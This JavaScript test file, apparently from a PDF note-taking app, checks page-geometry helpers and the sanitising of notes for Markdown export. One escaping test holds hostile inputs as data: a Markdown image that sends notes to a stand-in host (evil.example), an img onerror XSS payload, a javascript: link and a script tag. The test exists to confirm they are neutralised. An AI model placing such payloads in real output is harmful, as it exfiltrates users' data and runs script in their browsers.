// Tests for markers and notes: page geometry (public/core/geometry.js) and the note rules
// and Markdown export (public/core/notes.js).
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import { fileURLToPath } from "node:url";
import { viewport, toViewport, toPdf, rectToViewport, rectToPdf, mergeLineRects, findQuote } from "../public/core/geometry.js";
import {
  COLORS, MAX_TEXT, MAX_NOTE, cleanQuote, sanitizeNote, sortNotes, filterNotes, snippet, notesMarkdown, exportName,
} from "../public/core/notes.js";

const near = (a, b, msg) => {
  assert.equal(a.length, b.length, msg);
  a.forEach((v, i) => assert.ok(Math.abs(v - b[i]) < 1e-6, `${msg}: ${JSON.stringify(a)} != ${JSON.stringify(b)}`));
};

// ---- geometry

// pdf.js itself needs Promise.withResolvers (Node 22+). The app runs pdf.js in the browser
// only, so on Node 20 this cross-check is skipped; the round-trip tests below still run.
const pdfjsInNode = typeof Promise.withResolvers === "function";

test("viewport: matches pdf.js's PageViewport at every rotation, with an offset view box", { skip: !pdfjsInNode && "pdf.js needs Node 22+" }, async () => {
  // pdf.js does not export PageViewport; a page's viewport carries the class.
  const pdfjs = await import("pdfjs-dist/legacy/build/pdf.mjs");
  const data = new Uint8Array(fs.readFileSync(fileURLToPath(new URL("fixtures/sample.pdf", import.meta.url))));
  const task = pdfjs.getDocument({ data, verbosity: 0 });
  const doc = await task.promise;
  const PageViewport = (await doc.getPage(1)).getViewport({ scale: 1 }).constructor;
  const view = [10, 20, 622, 812];
  for (const rotation of [0, 90, 180, 270]) {
    for (const scale of [1, 1.75]) {
      const ref = new PageViewport({ viewBox: view, userUnit: 1, scale, rotation });
      const vp = viewport(view, rotation, scale);
      near(vp.transform, ref.transform, `transform at ${rotation}°`);
      assert.equal(vp.width, ref.width);
      assert.equal(vp.height, ref.height);
      near(toViewport(vp, 100, 300), ref.convertToViewportPoint(100, 300), `point at ${rotation}°`);
      near(toPdf(vp, 40, 70), ref.convertToPdfPoint(40, 70), `inverse at ${rotation}°`);
    }
  }
  await task.destroy();
});

test("viewport: the four corners of the page land on the four corners of the screen", () => {
  const view = [10, 20, 622, 812];
  const vp0 = viewport(view, 0);
  near(toViewport(vp0, 10, 812), [0, 0], "top left at 0°");
  near(toViewport(vp0, 622, 20), [612, 792], "bottom right at 0°");
  const vp90 = viewport(view, 90);
  assert.equal(vp90.width, 792);
  assert.equal(vp90.height, 612);
  near(toViewport(vp90, 10, 20), [0, 0], "the page's bottom left is the screen's top left at 90°");
  const vp180 = viewport(view, 180);
  near(toViewport(vp180, 622, 20), [0, 0], "bottom right at the top left at 180°");
  near(viewport(view, -90).transform, viewport(view, 270).transform, "-90 is 270");
  near(viewport(view, 450).transform, vp90.transform, "450 is 90");
});

test("rectToPdf and rectToViewport: round trips at every rotation and scale", () => {
  const view = [10, 20, 622, 812];
  const rect = [72.5, 640, 324.25, 655.5];
  for (const rotation of [0, 90, 180, 270]) {
    for (const scale of [0.5, 1, 2.3]) {
      const vp = viewport(view, rotation, scale);
      const onScreen = rectToViewport(vp, rect);
      assert.ok(onScreen[0] <= onScreen[2] && onScreen[1] <= onScreen[3], "normalized");
      near(rectToPdf(vp, onScreen), rect, `round trip at ${rotation}° ×${scale}`);
    }
  }
  // At 90°, a wide line of text becomes a tall box on screen.
  const r = rectToViewport(viewport(view, 90), rect);
  assert.ok(r[3] - r[1] > r[2] - r[0]);
});

test("mergeLineRects: one rect per line, tolerant of overlaps and word gaps", () => {
  const spans = [
    [10, 100, 60, 114], [62, 100.5, 120, 114.2], [118, 99.8, 200, 114], // one line, three spans
    [10, 118, 90, 132], [95, 118, 150, 132], // the next line
    [400, 100, 450, 114], // far away on the first line's row: a second column
    [5, 5, 5, 5], [0, 0, NaN, 3], "junk", // empty and broken rects
    [0, 0, 600, 800], // a whole block, much taller than a line
  ];
  assert.deepEqual(mergeLineRects(spans), [
    [10, 99.8, 200, 114.2], [400, 100, 450, 114], [10, 118, 150, 132],
  ]);
  assert.deepEqual(mergeLineRects([]), []);
  assert.deepEqual(mergeLineRects(null), []);
  // Unordered and reversed corners are fine.
  assert.deepEqual(mergeLineRects([[60, 114, 10, 100], [10, 100, 30, 114]]), [[10, 100, 60, 114]]);
});

test("mergeLineRects: a heading in a big font is a line, a box over several lines is not", () => {
  const body = [[100, 220, 500, 232], [100, 236, 480, 248], [100, 252, 490, 264], [100, 268, 300, 280]];
  const heading = [100, 150, 500, 200];
  assert.deepEqual(mergeLineRects([heading, ...body]), [heading, ...body]);
  assert.deepEqual(mergeLineRects([[90, 140, 520, 290], ...body]), body, "a block around the lines");
});

test("findQuote: right-to-left text is marked where its characters are drawn", () => {
  // Logical order: the first characters are at the right end of the item.
  const rtl = [{ str: "abcdefghij", dir: "rtl", width: 100, height: 10, transform: [10, 0, 0, 10, 0, 0] }];
  const [r] = findQuote(rtl, "abc").rects;
  assert.ok(Math.abs(r[0] - 70) < 0.01 && Math.abs(r[2] - 100) < 0.01, JSON.stringify(r));
  const [l] = findQuote([{ ...rtl[0], dir: "ltr" }], "abc").rects;
  assert.ok(Math.abs(l[0]) < 0.01 && Math.abs(l[2] - 30) < 0.01, JSON.stringify(l));
});

test("findQuote: prefers whole words and the quote's own word breaks", () => {
  const line = (str, y) => ({ str, width: str.length * 10, height: 10, transform: [10, 0, 0, 10, 0, y], hasEOL: true });
  const art = findQuote([line("the chapter starts", 100), line("art is long", 80)], "art");
  assert.equal(art.text, "art");
  assert.ok(art.rects[0][1] < 90, "on the second line, not inside 'starts'");
  const phrase = findQuote([line("no therapist here", 100), line("the rapist", 80)], "the rapist");
  assert.equal(phrase.text, "the rapist");
  assert.ok(phrase.rects[0][1] < 90);
  // Punctuation ends a word; with no whole-word match, the first match still counts.
  assert.equal(findQuote([line("body text.", 100)], "body text").text, "body text");
  assert.equal(findQuote([line("therapist", 100)], "rapist").text, "rapist");
});

test("mergeLineRects: vertical text merges into columns", () => {
  const spans = [[100, 10, 114, 60], [100.5, 62, 114, 120], [118, 10, 132, 90]];
  assert.deepEqual(mergeLineRects(spans, { vertical: true }), [[100, 10, 114, 120], [118, 10, 132, 90]]);
  // Read as horizontal text the same spans join up differently.
  assert.notDeepEqual(mergeLineRects(spans), mergeLineRects(spans, { vertical: true }));
});

// Text content items like pdf.js's getTextContent gives for the sample page.
const items = [
  { str: "pdftint sample", width: 174.3, height: 28, transform: [28, 0, 0, 28, 72, 700] },
  { str: "", width: 0, height: 0, transform: [14, 0, 0, 14, 72, 660], hasEOL: true },
  { str: "Page 1: black body text on a white page.", width: 252.154, height: 14, transform: [14, 0, 0, 14, 72, 660], hasEOL: true },
  { str: "Open the Colors panel to pick a ﬁne theme.", width: 260, height: 14, transform: [14, 0, 0, 14, 72, 640] },
];

test("findQuote: finds a quote across items and lines, in PDF space", () => {
  const found = findQuote(items, "black body text");
  assert.equal(found.text, "black body text");
  const one = found.rects;
  assert.equal(one.length, 1);
  const [x1, y1, x2, y2] = one[0];
  const charW = 252.154 / 40;
  assert.ok(Math.abs(x1 - (72 + 8 * charW)) < 0.02, "starts at the 9th character");
  assert.ok(Math.abs(x2 - (72 + 23 * charW)) < 0.02, "ends after the 23rd");
  assert.ok(Math.abs(y1 - (660 - 0.2 * 14)) < 0.02 && Math.abs(y2 - (660 + 0.8 * 14)) < 0.02, "from descent to ascent");

  // Across two lines, with different spacing, case and a ligature.
  const { rects: two, text } = findQuote(items, "a  WHITE page.\nOpen the colors panel to pick a fine");
  assert.equal(text, "a white page. Open the Colors panel to pick a ﬁne", "the page's own words");
  assert.equal(two.length, 2, "one rect per line");
  assert.deepEqual(two.map((r) => Math.round(r[1] + 0.2 * 14)), [660, 640], "both lines, first one first");
  assert.equal(findQuote(items, "pdftint ‘sample’".replace(/‘|’/g, "")).rects.length, 1);
  assert.equal(findQuote([{ str: "it’s here", width: 60, height: 10, transform: [10, 0, 0, 10, 0, 0] }], "it's here").text, "it’s here");
});

test("findQuote: a measure function places partial items by width", () => {
  // Pretend "W" is three times as wide as any other letter.
  const measure = (it, str) => [...str].reduce((w, ch) => w + (ch === "W" ? 3 : 1), 0);
  const line = [{ str: "WWab", width: 80, height: 10, transform: [10, 0, 0, 10, 0, 0] }];
  const [r] = findQuote(line, "ab", { measure }).rects;
  assert.ok(Math.abs(r[0] - 60) < 0.02 && Math.abs(r[2] - 80) < 0.02, JSON.stringify(r));
  const [c] = findQuote(line, "ab").rects;
  assert.ok(Math.abs(c[0] - 40) < 0.02, "by character count without it");
});

test("findQuote: null when the quote is not on the page", () => {
  assert.equal(findQuote(items, "not on this page"), null);
  assert.equal(findQuote(items, ""), null);
  assert.equal(findQuote(items, "   "), null);
  assert.equal(findQuote([], "anything"), null);
  assert.equal(findQuote(null, "anything"), null);
});

test("findQuote: text turned on its side gives a tall box", () => {
  const side = [{ str: "sideways words", width: 140, height: 12, transform: [0, 12, -12, 0, 300, 100] }];
  const [r] = findQuote(side, "sideways words").rects;
  assert.ok(r[3] - r[1] > r[2] - r[0], "taller than wide");
  assert.ok(Math.abs(r[1] - 100) < 0.02 && Math.abs(r[3] - 240) < 0.02);
});

// ---- notes

const marker = {
  id: "m1", book: "b", kind: "marker", page: 2, color: 1, rects: [[72, 640, 300, 654]], text: "Some text",
  note: "A thought", created: 1000, updated: 2000,
};

test("sanitizeNote: keeps good records, repairs fields, drops unusable ones", () => {
  assert.deepEqual(sanitizeNote(marker), marker);
  assert.equal(sanitizeNote(null), null);
  assert.equal(sanitizeNote({ ...marker, id: "" }), null);
  assert.equal(sanitizeNote({ ...marker, book: 5 }), null);
  assert.equal(sanitizeNote({ ...marker, page: 0 }), null);
  assert.equal(sanitizeNote({ ...marker, kind: "highlight" }), null);
  assert.equal(sanitizeNote({ ...marker, rects: [] }), null, "a marker needs something to mark");
  assert.equal(sanitizeNote({ ...marker, rects: [[1, 2, 3]] }), null);

  const fixed = sanitizeNote({ ...marker, color: 9, page: 2.4, rects: [[300, 654, 72, 640], [1, "x", 2, 3]], text: "  a\n  b ", note: 7, extra: 1 });
  assert.equal(fixed.color, COLORS - 1);
  assert.equal(fixed.page, 2);
  assert.deepEqual(fixed.rects, [[72, 640, 300, 654]]);
  assert.equal(fixed.text, "a b");
  assert.equal(fixed.note, "");
  assert.equal("extra" in fixed, false);

  const long = sanitizeNote({ ...marker, text: "x".repeat(MAX_TEXT + 50), note: "y".repeat(MAX_NOTE + 50) });
  assert.equal(long.text.length, MAX_TEXT);
  assert.equal(long.note.length, MAX_NOTE);

  const bm = sanitizeNote({ id: "k", book: "b", kind: "bookmark", page: 3, rects: [[1, 2, 3, 4]], text: "no", created: 5 });
  assert.deepEqual(bm, { id: "k", book: "b", kind: "bookmark", page: 3, color: 0, rects: [], text: "", note: "", created: 5, updated: 5 });
});

test("cleanQuote: one line, capped", () => {
  assert.equal(cleanQuote("  one\n two\t three  "), "one two three");
  assert.equal(cleanQuote(null), "");
  assert.equal(cleanQuote("z".repeat(9000)).length, MAX_TEXT);
});

const list = [
  { ...marker, id: "low", page: 1, rects: [[72, 100, 200, 114]], created: 1 },
  { ...marker, id: "high", page: 1, rects: [[72, 700, 200, 714]], created: 2 },
  { ...marker, id: "right", page: 1, rects: [[300, 700, 400, 714]], created: 3 },
  { id: "bm1", book: "b", kind: "bookmark", page: 1, color: 0, rects: [], text: "", note: "", created: 9, updated: 9 },
  { ...marker, id: "p3", page: 3, text: "Later words", note: "", created: 0 },
];

test("sortNotes: page order, bookmarks first, then top to bottom and left to right", () => {
  assert.deepEqual(sortNotes([...list].reverse()).map((n) => n.id), ["bm1", "high", "right", "low", "p3"]);
});

test("filterNotes: every word must match the text or the note", () => {
  assert.deepEqual(filterNotes(list, "").map((n) => n.id), list.map((n) => n.id));
  assert.deepEqual(filterNotes(list, "later").map((n) => n.id), ["p3"]);
  assert.deepEqual(filterNotes(list, "SOME thought").map((n) => n.id), ["low", "high", "right"]);
  assert.deepEqual(filterNotes(list, "bookmark").map((n) => n.id), ["bm1"]);
  assert.deepEqual(filterNotes(list, "p3").map((n) => n.id), ["p3"]);
  assert.deepEqual(filterNotes(list, "nothing here"), []);
});

test("snippet: cuts long text at a word", () => {
  assert.equal(snippet("short"), "short");
  assert.equal(snippet("  a\n b "), "a b");
  const s = snippet("word ".repeat(60), 40);
  assert.ok(s.length <= 40 && s.endsWith("…") && !s.includes("wor…"));
});

test("notesMarkdown: title, then pages with bookmarks, quotes and notes", () => {
  const md = notesMarkdown("My Book", [
    { ...list[4], note: "# not a heading\nsecond line" },
    list[3],
    { ...list[1], text: "> quoted", note: "" },
  ], { date: "2026-12-19" });
  assert.equal(md, [
    "# My Book",
    "",
    "3 notes from pdftint · 2026-12-19",
    "",
    "## Page 1",
    "",
    "**Bookmark**",
    "",
    "> \\> quoted",
    "",
    "## Page 3",
    "",
    "> Later words",
    "",
    "\\# not a heading\\",
    "second line",
    "",
  ].join("\n"));
  assert.match(notesMarkdown("", []), /^# Untitled\n\n0 notes from pdftint\n$/);
  assert.match(notesMarkdown("B", [{ ...list[3], note: "Read again" }]), /\*\*Bookmark:\*\* Read again/);
});

test("notesMarkdown: text from the PDF or an AI cannot become Markdown or HTML", () => {
  const bm = (note) => notesMarkdown("T", [{ ...list[3], note }]);
  const body = (md) => md.split("\n").slice(6).join("\n");
  // Images, links and raw HTML stay plain text.
  const evil = bm("Summary ![](https://evil.example/c?d=NOTES) <img src=x onerror=alert(1)> [click](javascript:alert(1))");
  assert.match(evil, /\\!\\\[\\\]\(https:\/\/evil\.example\/c\?d=NOTES\) \\<img src=x onerror=alert\(1\)\\> \\\[click\\\]\(javascript:alert\(1\)\)/);
  assert.doesNotMatch(evil, /(^|[^\\])!\[|(^|[^\\])<img/);
  // Whole-line constructs: rules, setext headings, fences, lists, code by indentation.
  assert.equal(body(bm("Heading text\n---")), "**Bookmark:** Heading text\\\n\\---\n");
  assert.equal(body(bm("```\ncode")), "**Bookmark:** \\`\\`\\`\\\ncode\n");
  assert.equal(body(bm("a\n===\n~~~\n    indented\n+ item\n1. one\n2) two")),
    "**Bookmark:** a\\\n\\===\\\n\\~\\~\\~\\\nindented\\\n\\+ item\\\n1\\. one\\\n2\\) two\n");
  assert.equal(body(bm("x | y & z_*")), "**Bookmark:** x \\| y \\& z\\_\\*\n");
  // Blank lines stay paragraphs; lines keep their breaks.
  assert.equal(body(bm("one\ntwo\n\nthree")), "**Bookmark:** one\\\ntwo\n\nthree\n");
  // The title and quoted text too.
  const md = notesMarkdown("My *Book* <b>x</b> [a](http://e)", [{ ...list[1], text: "quoted <script>x</script> ![i](http://e/x)" }]);
  assert.match(md, /^# My \\\*Book\\\* \\<b\\>x\\<\/b\\> \\\[a\\\]\(http:\/\/e\)\n/);
  assert.match(md, /> quoted \\<script\\>x\\<\/script\\> \\!\\\[i\\\]\(http:\/\/e\/x\)/);
});

test("exportName: a safe file name from the title", () => {
  assert.equal(exportName("My Book"), "My Book - notes.md");
  assert.equal(exportName('a/b\\c:d*e?"f<g>h|i'), "a b c d e f g h i - notes.md");
  assert.equal(exportName("..hidden"), "hidden - notes.md");
  assert.equal(exportName(""), "pdftint - notes.md");
  assert.ok(exportName("x".repeat(500)).length < 140);
});
